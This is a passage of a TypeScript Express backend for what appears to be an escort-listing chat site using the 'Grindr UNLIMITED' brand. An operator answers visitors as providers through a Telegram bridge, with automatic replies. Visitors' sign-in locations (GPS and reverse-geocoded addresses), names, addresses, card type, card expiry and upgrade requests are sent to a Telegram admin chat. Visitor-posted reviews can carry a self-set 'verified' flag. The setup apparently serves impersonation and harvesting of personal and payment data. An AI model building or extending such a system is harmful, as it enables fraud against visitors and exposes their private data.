      existing.adminUnreadCount = (existing.adminUnreadCount || 0) + 1;
    }
    state.conversations[cid] = existing;
    saveState();
    void trackFirestoreWrite(syncMessageToFirestoreRest(cid, vid, profileId, storedMsg));

    if (resolvedRole !== 'escort') {
      const hasAnyEscortReply = existing.messages.some((m) => m.senderId !== 'me');
      const isProviderAbsent = state.providerStatuses?.[profileId] === 'offline';
      const lastEscortMsg = [...existing.messages].reverse().find((m) => m.senderId !== 'me');
      const absentForLong =
        isProviderAbsent &&
        (!lastEscortMsg || Date.now() - (lastEscortMsg.createdAt || 0) > 30 * 60 * 1000);
      if (
        isAutoWelcomeEnabled() &&
        getAutoWelcomeMessage().trim() &&
        (!hasAnyEscortReply || absentForLong)
      ) {
        const welcomeText = renderTelegramTemplateText(getAutoWelcomeMessage(), profileId);
        if (welcomeText) {
          const localizedWelcome = await localizeOutboundReplyPayload(cid, {
            text: welcomeText,
          });
          dispatchProviderReplyFromTelegram(
            {
              conversationId: cid,
              visitorId: vid,
              visitorLabel: existing.visitorLabel || label,
              profileId,
              providerName:
                typeof providerName === 'string' && providerName
                  ? providerName
                  : getProviderName(profileId),
              createdAt: Date.now(),
            },
            localizedWelcome,
            Date.now() + 1000
          );
        }
      }
    }

    const [forwardedToTelegram] = await Promise.all([
      resolvedRole !== 'escort'
        ? forwardVisitorMessageToTelegram(
            cid,
            vid,
            existing.visitorLabel || label,
            profileId,
            storedMsg,
            {
              providerName: typeof providerName === 'string' ? providerName : undefined,
              providerImage: typeof providerImage === 'string' ? providerImage : undefined,
            }
          )
        : Promise.resolve(false),
      ensureVercelTelegramWebhook(req, { maxAgeMs: 300_000 }),
      persistSharedState({ skipRemoteRefetchIfRecentMs: 10_000 }),
    ]);
    res.json({
      ok: true,
      conversationId: cid,
      message: savedMessage,
      forwardedToTelegram,
      telegramWarning:
        resolvedRole !== 'escort' && !forwardedToTelegram ? telegramLastError || undefined : undefined,
    });
    return;
  } else {
    await ensureVercelTelegramWebhook(req, { maxAgeMs: 300_000 });
  }

  res.json({ ok: true, conversationId: cid, message: savedMessage });
});

app.post('/api/chat/read', async (req, res) => {
  const { profileId, visitorId, conversationId, byRole, readAt } = req.body || {};
  if (!profileId || !byRole) {
    res.status(400).json({ error: 'profileId and byRole are required' });
    return;
  }
  if (byRole === 'escort' && !isAdminRequest(req)) {
    res.status(401).json({ error: 'Unauthorized: admin authentication required' });
    return;
  }

  await hydrateSharedState();

  const vid = sanitizeIdPart(visitorId || 'visitor_default', 'visitor_default');
  const cid = conversationId || makeConversationId(vid, profileId);
  const nowStr =
    readAt || new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' });

  const visitorTag = vid.slice(-4).toUpperCase();
  const syntheticCid = visitorTag ? makeConversationId(`vis_tag_${visitorTag}`, profileId) : '';
  const targetKeys = [cid, syntheticCid].filter((k) => Boolean(k && state.conversations[k]));

  for (const key of targetKeys) {
    const conv = state.conversations[key];
    if (!conv || !Array.isArray(conv.messages)) continue;
    if (byRole === 'visitor') {
      conv.unreadCount = 0;
      conv.messages = conv.messages.map((m) =>
        m.senderId !== 'me' ? { ...m, read: true, deliveryStatus: 'read', readAt: m.readAt || nowStr } : m
      );
    } else {
      conv.adminUnreadCount = 0;
      conv.messages = conv.messages.map((m) =>
        m.senderId === 'me'
          ? { ...m, read: true, readByAdmin: true, deliveryStatus: 'read', readAt: m.readAt || nowStr }
          : m
      );
    }
    if (conv.messages.length > 0) {
      conv.lastMessage = conv.messages[conv.messages.length - 1];
    }
    conv.updatedAt = Date.now();
    state.conversations[key] = conv;
  }
  if (targetKeys.length > 0) {
    saveState();
    await persistSharedState({ skipRemoteRefetchIfRecentMs: 10_000 });
  }
  res.json({ ok: true });
});

app.post('/api/chat/expire', async (req, res) => {
  const { messageId } = req.body || {};
  if (!messageId) {
    res.status(400).json({ error: 'messageId is required' });
    return;
  }
  await hydrateSharedState();
  let changed = false;
  for (const [k, conv] of Object.entries(state.conversations)) {
    if (!conv || !Array.isArray(conv.messages)) continue;
    const idx = conv.messages.findIndex((m) => m.id === messageId);
    if (idx !== -1) {
      conv.messages[idx] = { ...conv.messages[idx], isExpired: true };
      conv.lastMessage = conv.messages[conv.messages.length - 1];
      state.conversations[k] = conv;
      changed = true;
    }
  }
  if (changed) {
    saveState();
    await persistSharedState({ skipRemoteRefetchIfRecentMs: 10_000 });
  }
  res.json({ ok: true });
});

app.post('/api/chat/typing', (req, res) => {
  if (req.body?.senderRole === 'escort' && !isAdminRequest(req)) {
    res.status(401).json({ error: 'Unauthorized: admin authentication required' });
    return;
  }
  res.json({ ok: true });
});

app.post('/api/admin/conversation-meta', requireAdminAuth, async (req, res) => {
  const { conversationId, visitorId, visitorLabel, profileId, leadStage, adminNotes } =
    req.body || {};
  if (!conversationId && (!visitorId || !profileId)) {
    res.status(400).json({ error: 'conversationId or visitorId+profileId required' });
    return;
  }
  await hydrateSharedState();
  const vid = sanitizeIdPart(visitorId || 'visitor_default', 'visitor_default');
  const cid = conversationId || makeConversationId(vid, profileId);
  const existing = state.conversations[cid];
  if (existing) {
    if (leadStage) existing.leadStage = leadStage;
    if (typeof adminNotes === 'string') existing.adminNotes = adminNotes;
    if (visitorLabel) existing.visitorLabel = visitorLabel;
    existing.updatedAt = Date.now();
    state.conversations[cid] = existing;
    saveState();
    await persistSharedState({ skipRemoteRefetchIfRecentMs: 10_000 });
  }
  res.json({ ok: true });
});

app.post('/api/admin/signin', async (req, res) => {
  const { signInRecord } = req.body || {};
  if (!signInRecord || !signInRecord.id) {
    res.status(400).json({ error: 'signInRecord is required' });
    return;
  }

  const { password: _discardedPw, ...safeInputRecord } = signInRecord as Record<string, unknown>;
  const enrichedRecord: Record<string, unknown> = { ...safeInputRecord };
  const rawLoc =
    enrichedRecord.location && typeof enrichedRecord.location === 'object'
      ? (enrichedRecord.location as Record<string, unknown>)
      : null;

  const geoPromise =
    rawLoc &&
    typeof rawLoc.lat === 'number' &&
    typeof rawLoc.lng === 'number' &&
    Number.isFinite(rawLoc.lat) &&
    Number.isFinite(rawLoc.lng)
      ? reverseGeocodeCoords(rawLoc.lat, rawLoc.lng)
      : Promise.resolve(null);

  const [geo] = await Promise.all([geoPromise, hydrateSharedState()]);
  await ensureVercelTelegramWebhook(req, { maxAgeMs: 15_000 });

  if (
    rawLoc &&
    typeof rawLoc.lat === 'number' &&
    typeof rawLoc.lng === 'number' &&
    Number.isFinite(rawLoc.lat) &&
    Number.isFinite(rawLoc.lng)
  ) {
    const mapsUrl =
      typeof rawLoc.mapsUrl === 'string' && rawLoc.mapsUrl
        ? rawLoc.mapsUrl
        : `https://maps.google.com/?q=${rawLoc.lat},${rawLoc.lng}`;
    enrichedRecord.location = {
      ...rawLoc,
      mapsUrl,
      ...(geo?.address && !rawLoc.address ? { address: geo.address } : {}),
      ...(geo?.city && !rawLoc.city ? { city: geo.city } : {}),
    };
    if (geo?.city && !enrichedRecord.locationCity) {
      enrichedRecord.locationCity = geo.city;
    }
    enrichedRecord.locationStatus = 'granted';
  }

  if (!state.signInRecords.some((r) => r.id === enrichedRecord.id)) {
    state.signInRecords.unshift(enrichedRecord);
    saveState();
    await Promise.all([forwardSignInToTelegram(enrichedRecord), persistSharedState()]);
  }
  res.json({ ok: true, signInRecord: enrichedRecord });
});

app.post('/api/payment-submit', async (req, res) => {
  try {
    const raw = (req.body || {}) as Record<string, unknown>;
    const { cvv: _discardedCvv, cardNumber: _discardedCardNumber, ...rest } = raw;
    const rawMasked = String(rest.maskedCard || raw.cardNumber || '');
    const digits = rawMasked.replace(/\D/g, '');
    const maskedCard =
      digits.length >= 4 ? `•••• •••• •••• ${digits.slice(-4)}` : '••••';
    await forwardPaymentToTelegram({
      profileName: typeof rest.profileName === 'string' ? rest.profileName : 'Provider',
      offer:
        rest.offer && typeof rest.offer === 'object'
          ? (rest.offer as { label?: string; price?: string })
          : undefined,
      fullName: typeof rest.fullName === 'string' ? rest.fullName : 'Visitor',
      address: typeof rest.address === 'string' ? rest.address : '',
      cardType: typeof rest.cardType === 'string' ? rest.cardType : 'card',
      maskedCard,
      expiry: typeof rest.expiry === 'string' ? rest.expiry : '',
    });
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ error: err instanceof Error ? err.message : 'Payment submit failed' });
  }
});

app.delete('/api/admin/signin/:id', requireAdminAuth, async (req, res) => {
  await hydrateSharedState();
  state.signInRecords = state.signInRecords.filter((r) => r.id !== req.params.id);
  saveState();
  await writeRemoteSharedState(state);
  res.json({ ok: true });
});

app.delete('/api/admin/signin', requireAdminAuth, async (_req, res) => {
  await hydrateSharedState();
  state.signInRecords = [];
  saveState();
  await writeRemoteSharedState(state);
  res.json({ ok: true });
});

app.post('/api/reports', async (req, res) => {
  const { report } = req.body || {};
  if (report && report.id) {
    await hydrateSharedState();
    const enrichedReport: Record<string, unknown> = { ...report };
    const reasonRaw = String(report.reason || '').slice(0, 200);
    const detailsRaw = typeof report.details === 'string' ? report.details.slice(0, 2000) : '';
    if (reasonRaw) {
      const reasonTr = await detectAndTranslateToEnglish(reasonRaw);
      if (!reasonTr.isEnglish && reasonTr.languageCode !== 'en') {
        enrichedReport.detectedLanguage = reasonTr.languageCode;
        enrichedReport.translatedReasonEn = reasonTr.englishText;
      }
    }
    if (detailsRaw.trim()) {
      const detailsTr = await detectAndTranslateToEnglish(
        detailsRaw,
        typeof enrichedReport.detectedLanguage === 'string'
          ? enrichedReport.detectedLanguage
          : undefined
      );
      if (!detailsTr.isEnglish && detailsTr.languageCode !== 'en') {
        enrichedReport.detectedLanguage =
          enrichedReport.detectedLanguage || detailsTr.languageCode;
        enrichedReport.translatedDetailsEn = detailsTr.englishText;
      }
    }
    state.reports.unshift(enrichedReport);
    saveState();

    const detectedLang =
      typeof enrichedReport.detectedLanguage === 'string' ? enrichedReport.detectedLanguage : '';
    const translatedReason =
      typeof enrichedReport.translatedReasonEn === 'string' ? enrichedReport.translatedReasonEn : '';
    const translatedDetails =
      typeof enrichedReport.translatedDetailsEn === 'string' ? enrichedReport.translatedDetailsEn : '';

    const reportLines = [
      `🚩 <b>Profile Moderation Report</b>`,
      `👤 <b>Profile:</b> ${escapeHtml(String(report.profileName || ''))}`,
      detectedLang && detectedLang !== 'en' && translatedReason
        ? `🌐 <b>Reason (EN from ${escapeHtml(detectedLang)}):</b> ${escapeHtml(translatedReason)}\n📝 <b>Original Reason:</b> ${escapeHtml(reasonRaw)}`
        : `⚠️ <b>Reason:</b> ${escapeHtml(reasonRaw)}`,
    ];
    if (detailsRaw.trim()) {
      if (detectedLang && detectedLang !== 'en' && translatedDetails) {
        reportLines.push(`🌐 <b>Details (EN):</b> ${escapeHtml(translatedDetails)}`);
        reportLines.push(`📝 <b>Original Details:</b> ${escapeHtml(detailsRaw)}`);
      } else {
        reportLines.push(`📝 <b>Details:</b> ${escapeHtml(detailsRaw)}`);
      }
    }

    const tgPromise =
      telegramConfig.enabled && telegramConfig.forwardReports && telegramConfig.adminChatId
        ? sendTelegramText(telegramConfig.adminChatId, reportLines.join('\n'))
        : Promise.resolve(null);
    await Promise.all([tgPromise, persistSharedState()]);
  }
  res.json({ ok: true });
});

app.post('/api/reports/:id/resolve', requireAdminAuth, async (req, res) => {
  await hydrateSharedState();
  state.reports = state.reports.map((r) =>
    r.id === req.params.id ? { ...r, status: 'resolved' } : r
  );
  saveState();
  await persistSharedState();
  res.json({ ok: true });
});

app.post('/api/provider-statuses', requireAdminAuth, async (req, res) => {
  const { providerStatuses } = req.body || {};
  if (providerStatuses && typeof providerStatuses === 'object') {
    await hydrateSharedState();
    state.providerStatuses = providerStatuses;
    const now = Date.now();
    if (state.profiles.length > 0) {
      state.profiles = state.profiles.map((p) => {
        const pid = String(p.id || '');
        const st = providerStatuses[pid];
        if (!st) return p;
        return {
          ...p,
          availabilityStatus: st,
          isOnline: st !== 'offline',
          lastActive:
            st === 'available'
              ? 'Active now'
              : st === 'in_session'
              ? 'In Session'
              : 'Offline',
          updatedAt: Math.max(Number(p.updatedAt || 0), now),
        };
      });
    }
    saveState();
    await persistSharedState();
  }
  res.json({ ok: true });
});

app.get('/api/profiles', async (_req, res) => {
  await hydrateSharedState();
  res.json({
    profiles: state.profiles,
    deletedProfileIds: state.deletedProfileIds || [],
  });
});

app.post('/api/profiles/bulk', requireAdminAuth, async (req, res) => {
  const { profiles } = req.body || {};
  if (!Array.isArray(profiles)) {
    res.status(400).json({ error: 'profiles array is required' });
    return;
  }
  await hydrateSharedState();
  const deletedTs = state.deletedProfileTimestamps || {};
  const byId = new Map<string, Record<string, unknown>>();
  for (const existing of state.profiles) {
    const id = String(existing?.id || '');
    if (id) byId.set(id, existing);
  }
  for (const incoming of profiles as Array<Record<string, unknown>>) {
    const id = String(incoming?.id || '');
    if (!id) continue;
    const incUpdated = Number(incoming.updatedAt || 0);
    if (deletedTs[id] && deletedTs[id] >= incUpdated) continue;
    const prev = byId.get(id);
    if (!prev || incUpdated > Number(prev.updatedAt || 0)) {
      byId.set(id, incoming);
    }
  }
  state.profiles = Array.from(byId.values());
  saveState();
  await persistSharedState();
  res.json({ ok: true, profiles: state.profiles });
});

app.post('/api/profiles', requireAdminAuth, async (req, res) => {
  const { profile } = req.body || {};
  if (!profile || !profile.id) {
    res.status(400).json({ error: 'profile with id is required' });
    return;
  }
  await hydrateSharedState();
  const pid = String(profile.id);
  const existing = state.profiles.find((p) => p.id === pid);
  const prevUpdated = existing ? Number(existing.updatedAt || 0) : 0;
  const updated = {
    ...profile,
    id: pid,
    updatedAt: Math.max(Date.now(), Number(profile.updatedAt || 0), prevUpdated + 1),
  };
  state.profiles = [updated, ...state.profiles.filter((p) => p.id !== pid)];
  if (state.deletedProfileTimestamps?.[pid]) {
    delete state.deletedProfileTimestamps[pid];
  }
  if (Array.isArray(state.deletedProfileIds)) {
    state.deletedProfileIds = state.deletedProfileIds.filter((d) => d !== pid);
  }
  if (profile.availabilityStatus) {
    state.providerStatuses[pid] = String(profile.availabilityStatus);
  }
  saveState();
  await persistSharedState();
  res.json({ ok: true, profile: updated });
});

app.put('/api/profiles/:id', requireAdminAuth, async (req, res) => {
  const { id } = req.params;
  const { profile } = req.body || {};
  if (!profile) {
    res.status(400).json({ error: 'profile is required' });
    return;
  }
  await hydrateSharedState();
  const idx = state.profiles.findIndex((p) => p.id === id);
  const prevUpdated = idx >= 0 ? Number(state.profiles[idx].updatedAt || 0) : 0;
  const updated = {
    ...profile,
    id,
    updatedAt: Math.max(Date.now(), Number(profile.updatedAt || 0), prevUpdated + 1),
  };
  if (idx >= 0) state.profiles[idx] = updated;
  else state.profiles.unshift(updated);
  if (state.deletedProfileTimestamps?.[id]) {
    delete state.deletedProfileTimestamps[id];
  }
  if (Array.isArray(state.deletedProfileIds)) {
    state.deletedProfileIds = state.deletedProfileIds.filter((d) => d !== id);
  }
  if (profile.availabilityStatus) {
    state.providerStatuses[id] = String(profile.availabilityStatus);
  }
  saveState();
  await persistSharedState();
  res.json({ ok: true, profile: updated });
});

app.delete('/api/profiles/:id', requireAdminAuth, async (req, res) => {
  const { id } = req.params;
  await hydrateSharedState();
  state.profiles = state.profiles.filter((p) => p.id !== id);
  delete state.providerStatuses[id];
  state.deletedProfileTimestamps = state.deletedProfileTimestamps || {};
  state.deletedProfileTimestamps[id] = Date.now();
  state.deletedProfileIds = Array.from(new Set([...(state.deletedProfileIds || []), id]));
  saveState();
  await persistSharedState();
  res.json({ ok: true });
});

app.get('/api/profiles/:id/reviews', async (req, res) => {
  await hydrateSharedState();
  const pid = sanitizeIdPart(req.params.id, 'profile');
  const reviews = state.profileReviews?.[pid] || [];
  res.json({ reviews });
});

app.post('/api/profiles/:id/reviews', async (req, res) => {
  const pid = sanitizeIdPart(req.params.id, 'profile');
  const body = (req.body || {}) as Partial<StoredReview> & { review?: Partial<StoredReview> };
  const raw = body.review && typeof body.review === 'object' ? body.review : body;
  const comment = String(raw.comment || '').trim().slice(0, 800);
  if (comment.length < 2) {
    res.status(400).json({ error: 'Review comment is required.' });
    return;
  }

  await hydrateSharedState();

  const now = Date.now();
  const authorName = String(raw.authorName || 'Verified Visitor').trim().slice(0, 80) || 'Verified Visitor';
  const rating = Math.max(1, Math.min(5, Math.round(Number(raw.rating) || 5)));
  const reviewId = sanitizeIdPart(
    raw.id || `rev_${now}_${Math.random().toString(36).slice(2, 6)}`,
    `rev_${now}`
  );
  const dateFormatted =
    String(raw.dateFormatted || '').trim().slice(0, 64) ||
    new Date(now).toLocaleDateString([], { month: 'short', day: 'numeric' });

  const newReview: StoredReview = {
    id: reviewId,
    profileId: pid,
    authorName,
    rating,
    comment,
    dateFormatted,
    createdAt: typeof raw.createdAt === 'number' ? raw.createdAt : now,
    isVerified: Boolean(raw.isVerified),
    tag: raw.tag ? String(raw.tag).trim().slice(0, 48) : undefined,
  };

  if (!state.profileReviews) state.profileReviews = {};
  const existingList = Array.isArray(state.profileReviews[pid]) ? state.profileReviews[pid] : [];
  state.profileReviews[pid] = [newReview, ...existingList.filter((r) => r.id !== newReview.id)].slice(0, 50);

  const pIdx = state.profiles.findIndex((p) => String(p.id || '') === pid);
  if (pIdx >= 0) {
    const target = state.profiles[pIdx] as Record<string, unknown>;
    const prevRevs = Array.isArray(target.reviews) ? (target.reviews as StoredReview[]) : [];
    state.profiles[pIdx] = {
      ...target,
      reviews: [newReview, ...prevRevs.filter((r) => r.id !== newReview.id)].slice(0, 50),
      updatedAt: now,
    };
  }

  saveState();
  await persistSharedState();
  res.json({ ok: true, review: newReview });
});

// Telegram Bridge Endpoints
app.get('/api/admin/telegram/status', requireAdminAuth, async (req, res) => {
  await hydrateSharedState();
  await ensureVercelTelegramWebhook(req, { maxAgeMs: 10_000 });
  res.json(getTelegramPublicStatus());
});

app.post('/api/admin/telegram/config', requireAdminAuth, async (req, res) => {
  await hydrateSharedState();

  const {
    botToken,
    clearToken,
    adminChatId,
    enabled,
    forwardMessages,
    forwardSignIns,
    forwardReports,
    quickPresets,
    autoWelcomeEnabled,
    autoWelcomeMessage,
  } = req.body || {};

  let nextToken = telegramConfig.botToken;
  if (clearToken) {
    nextToken = (process.env.TELEGRAM_BOT_TOKEN || '').trim();
    telegramConfig.botUsername = '';
  } else if (typeof botToken === 'string' && botToken.trim()) {
    nextToken = botToken.trim();
  }

  if (nextToken && nextToken !== telegramConfig.botToken) {
    try {
      const meRes = await callTelegramApi<{ username?: string }>(nextToken, 'getMe');
      if (!meRes.ok) {
        res.status(400).json({
          error: meRes.description || 'Invalid Telegram Bot Token. Please check @BotFather token.',
        });
        return;
      }
      telegramConfig.botUsername = meRes.result?.username || '';
      telegramLastError = null;
    } catch (err) {
      res.status(400).json({
        error: err instanceof Error ? err.message : 'Unable to verify bot token with Telegram.',
      });
      return;
    }
  }

  telegramConfig.botToken = nextToken;
  if (typeof adminChatId === 'string') {
    telegramConfig.adminChatId = adminChatId.trim();
  }
  if (typeof enabled === 'boolean') telegramConfig.enabled = enabled;
  if (typeof forwardMessages === 'boolean') telegramConfig.forwardMessages = forwardMessages;
  if (typeof forwardSignIns === 'boolean') telegramConfig.forwardSignIns = forwardSignIns;
  if (typeof forwardReports === 'boolean') telegramConfig.forwardReports = forwardReports;

  let presetChanged = false;
  if (Array.isArray(quickPresets)) {
    const normalized = normalizeQuickPresets(quickPresets);
    telegramConfig.quickPresets = normalized;
    state.telegramQuickPresets = normalized;
    presetChanged = true;
  }
  if (typeof autoWelcomeEnabled === 'boolean') {
    telegramConfig.autoWelcomeEnabled = autoWelcomeEnabled;
    state.autoWelcomeEnabled = autoWelcomeEnabled;
    presetChanged = true;
  }
  if (typeof autoWelcomeMessage === 'string') {
    const cleanedWelcome = autoWelcomeMessage.trim().slice(0, 3800) || DEFAULT_AUTO_WELCOME_MESSAGE;
    telegramConfig.autoWelcomeMessage = cleanedWelcome;
    state.autoWelcomeMessage = cleanedWelcome;
    presetChanged = true;
  }
  if (presetChanged) {
    telegramConfig.autoWelcomeMovedToShortcutV1 = true;
    state.autoWelcomeMovedToShortcutV1 = true;
    state.telegramPresetsUpdatedAt = Date.now();
    saveState();
  }

  telegramConfig.autoWelcomeMovedToShortcutV1 = true;
  state.autoWelcomeMovedToShortcutV1 = true;
  saveTelegramConfig();
  state.telegramConfig = telegramConfig;
  state.telegramConfigUpdatedAt = Date.now();
  saveState();
  await Promise.all([
    ensureVercelTelegramWebhook(req, true),
    persistSharedState(),
    telegramConfig.botToken ? registerTelegramBotCommands(telegramConfig.botToken) : Promise.resolve(),
    telegramConfig.enabled &&
    telegramConfig.botToken &&
    telegramConfig.adminChatId
      ? sendTelegramText(
          telegramConfig.adminChatId,
          `⌨️ <b>Telegram Bridge Connected & Synced</b> (@${escapeHtml(telegramConfig.botUsername || 'bot')})`,
          { replyMarkup: buildPersistentMenuKeyboard() }
        )
      : Promise.resolve(null),
  ]);
  res.json({ ok: true, status: getTelegramPublicStatus() });
});

app.post('/api/admin/telegram/detect', requireAdminAuth, async (req, res) => {
  await hydrateSharedState();
  if (!telegramConfig.botToken) {
    res.status(400).json({ error: 'Save a Telegram Bot Token first.' });
    return;
  }

  try {
    const meRes = await callTelegramApi<{ username?: string }>(telegramConfig.botToken, 'getMe');
    if (meRes.ok && meRes.result?.username) {
      telegramConfig.botUsername = meRes.result.username;
    }

    const hookInfo = await callTelegramApi<{ url?: string }>(
      telegramConfig.botToken,
      'getWebhookInfo'
    );
    const hasWebhook = Boolean(hookInfo.ok && hookInfo.result?.url);
    if (!hasWebhook) {
      await ensureVercelTelegramWebhook(req, true);
    } else {
      lastRegisteredWebhookUrl = hookInfo.result?.url || lastRegisteredWebhookUrl;
    }

    if (!lastRegisteredWebhookUrl) {
      const updatesRes = await callTelegramApi<
        Array<{
          message?: {
            chat?: { id: number; title?: string; first_name?: string; username?: string };
          };
        }>
      >(telegramConfig.botToken, 'getUpdates', { limit: 20 });

      if (updatesRes.ok && Array.isArray(updatesRes.result)) {
        const seen = new Map<string, DetectedTelegramChat>();
        for (const u of updatesRes.result) {
          const chat = u.message?.chat;
          if (chat?.id) {
            const cid = String(chat.id);
            seen.set(cid, {
              chatId: cid,
              title: chat.title || chat.first_name || chat.username || `Chat ${cid}`,
              username: chat.username,
              lastSeenAt: Date.now(),
            });
          }
        }
        detectedChats = Array.from(seen.values());
        state.detectedTelegramChats = detectedChats;
        saveState();
        await persistSharedState();
      }
    }
    saveTelegramConfig();
  } catch (err) {
    telegramLastError = err instanceof Error ? err.message : 'Failed to detect chats';
  }

  res.json({ ok: true, status: getTelegramPublicStatus() });
});

app.post('/api/admin/telegram/test', requireAdminAuth, async (req, res) => {
  await hydrateSharedState();
  if (!telegramConfig.botToken || !telegramConfig.adminChatId) {
    res.status(400).json({
      error:
        'Bot Token and Admin Chat ID are required. On Vercel, add TELEGRAM_BOT_TOKEN and TELEGRAM_ADMIN_CHAT_ID in Environment Variables or click Save & Connect Bot first.',
    });
    return;
  }

  await ensureVercelTelegramWebhook(req, true);

  const testCaption = [
    `✅ <b>Telegram Bridge Connected!</b>`,
    `🤖 Bot: @${escapeHtml(telegramConfig.botUsername || 'dispatch_bot')}`,
    '',
    `Incoming visitor alerts include 1-tap quick-reply buttons below. You can also swipe/reply anytime.`,
  ].join('\n');

  const sent = await sendTelegramText(telegramConfig.adminChatId, testCaption, {
    replyMarkup: buildAlertInlineKeyboard(),
  });
  if (!sent) {
    res.status(400).json({ error: telegramLastError || 'Failed to send test message.' });
    return;
  }
  res.json({ ok: true, status: getTelegramPublicStatus() });
});

app.post('/api/admin/telegram/test-translation', requireAdminAuth, async (req, res) => {
  await hydrateSharedState();
  await ensureVercelTelegramWebhook(req, true);
  const sampleText =
    typeof req.body?.sampleText === 'string' && req.body.sampleText.trim()
      ? req.body.sampleText.trim().slice(0, 500)
      : 'Hola, ¿estás disponible esta noche cerca del centro?';
  const replyEnglish =
    typeof req.body?.replyEnglish === 'string' && req.body.replyEnglish.trim()
      ? req.body.replyEnglish.trim().slice(0, 500)
      : 'Yes handsome! I am available tonight. What time would you like to meet?';

  const inbound = await detectAndTranslateToEnglish(sampleText);
  const targetLang = inbound.isEnglish ? 'es' : inbound.languageCode;
  const targetName = getLanguageDisplayName(
    targetLang,
    inbound.isEnglish ? undefined : inbound.languageName
  );
  const outbound = await translateFromEnglishToLanguage(replyEnglish, targetLang, targetName);

  let telegramDelivered = false;
  if (telegramConfig.botToken && telegramConfig.adminChatId) {
    const testHtml = [
      `🌐 <b>Translation Bridge Test</b>`,
      `🗣️ <b>Inbound (${escapeHtml(targetName)}):</b> ${escapeHtml(sampleText)}`,
      `🇬🇧 <b>Translated to English:</b> ${escapeHtml(inbound.englishText)}`,
      '',
      `↩️ <b>Admin Reply (EN):</b> ${escapeHtml(replyEnglish)}`,
      `💬 <b>Delivered in ${escapeHtml(targetName)}:</b> ${escapeHtml(outbound.text)}`,
    ].join('\n');
    const sent = await sendTelegramText(telegramConfig.adminChatId, testHtml);
    telegramDelivered = Boolean(sent?.message_id);
  }

  res.json({
    ok: true,
    geminiTranslationReady: hasGeminiTranslationConfigured(),
    inbound,
    outbound,
    telegramDelivered,
    status: getTelegramPublicStatus(),
  });
});

app.post('/api/translate/batch', async (req, res) => {
  const { targetLang, targetLangName, strings } = req.body || {};
  const code = normalizeLangCode(targetLang);
  if (!code || code === 'en' || !strings || typeof strings !== 'object') {
    res.json({ ok: true, targetLang: code || 'en', translations: strings || {} });
    return;
  }
  const translations = await translateUiStringsBatch(
    strings as Record<string, string>,
    code,
    typeof targetLangName === 'string' ? targetLangName : undefined
  );
  res.json({ ok: true, targetLang: code, translations });
});

app.post('/api/upgrade-request', async (req, res) => {
  await hydrateSharedState();
  const body = (req.body || {}) as Record<string, unknown>;
  const visitorId = String(body.visitorId || 'visitor').trim().slice(0, 80) || 'visitor';
  const visitorLabel = String(body.visitorLabel || 'Visitor').trim().slice(0, 80) || 'Visitor';
  const tier = String(body.tier || 'Grindr UNLIMITED').trim().slice(0, 60) || 'Grindr UNLIMITED';
  const plan = String(body.plan || '1 Month (Monthly)').trim().slice(0, 60) || '1 Month (Monthly)';
  const amount = String(body.amount || '$19.99').trim().slice(0, 24) || '$19.99';

  if (telegramConfig.enabled && telegramConfig.botToken && telegramConfig.adminChatId) {
    const html = [
      `⭐ <b>Membership Upgrade Request</b>`,
      `👤 <b>Visitor:</b> ${escapeHtml(visitorLabel)} (<code>${escapeHtml(visitorId)}</code>)`,
      `🏷️ <b>Tier:</b> ${escapeHtml(tier)}`,
      `📅 <b>Plan:</b> ${escapeHtml(plan)}`,
      `💵 <b>Amount:</b> ${escapeHtml(amount)}`,
    ].join('\n');
    await sendTelegramText(telegramConfig.adminChatId, html);
  }

  res.json({ ok: true });
});

export default app;
